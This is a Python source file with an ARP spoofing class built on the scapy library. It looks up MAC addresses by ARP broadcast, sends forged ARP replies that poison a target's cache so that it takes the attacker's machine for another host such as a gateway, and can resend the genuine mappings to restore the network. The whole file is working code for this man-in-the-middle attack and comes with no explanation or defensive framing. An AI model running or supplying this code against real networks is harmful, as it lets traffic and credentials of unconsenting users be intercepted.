import scapy.all as scapy
import time

class arp_spoofer:
    def __init__(self, target_ip, gateway_ip):
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip


    def get_mac(self, ip):
        arp_request = scapy.ARP(pdst=ip)
        broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
        answered_list = scapy.srp(broadcast / arp_request, timeout=3, verbose=False)[0]

        if answered_list:
            return answered_list[0][1].hwsrc
        return None

    def spoof(self, target_ip, spoof_ip):
        target_mac = self.get_mac(target_ip)
        if target_mac:
            packet = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
            scapy.send(packet, verbose=False)

    def restore(self, destination_ip, source_ip):
        destination_mac = self.get_mac(destination_ip)
        source_mac = self.get_mac(source_ip)
        if destination_mac and source_mac:
            packet = scapy.ARP(op=2, pdst=destination_ip, hwdst=destination_mac, psrc=source_ip, hwsrc=source_mac)
            scapy.send(packet, count=4, verbose=False)